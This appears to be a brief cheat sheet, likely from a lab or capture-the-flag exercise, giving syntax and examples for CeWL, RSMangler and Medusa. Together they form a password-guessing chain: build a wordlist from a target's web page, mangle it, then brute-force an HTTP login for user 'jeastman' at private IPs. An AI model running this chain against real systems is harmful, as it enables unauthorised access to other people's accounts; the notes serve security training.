Cewl
> * **cewl -w _file_to_write_to_ -d _depth_ -v _site_to_make_wordlist_from_**
> > * Syntax for creating a wordlist with Cewl. (note: -v just means verbose, the ip is not a parameter of it.)
> > > * example: _cewl -w joewordlist.txt -d 5 -v 192.168.4.243/bios/Eastman.html_

RSMANGLER
> * **rsmangler --file _file_to_mangle_ --output _file_to_write_to_ --min _minimum_password_length_ --max _maximum_password_length_**
> > * Syntax for creating a mangled word list with RSMANGLER.
> > > * example: _rsmangler --file joewordlist.txt --output mangledjoelist.txt --min 9 --max 12_

Medusa
> * **medusa -h _host_ip_to_make_login_attempts_on_ -u _Username_to_try_ -P _password_file_made_with_rsmangler_ -M _module_to_execute_**
> > * syntax for password guessing with Medusa. 
> > > * example: _medusa -h 192.168.4.246 -u jeastman -P mangledjoelist.txt -M http_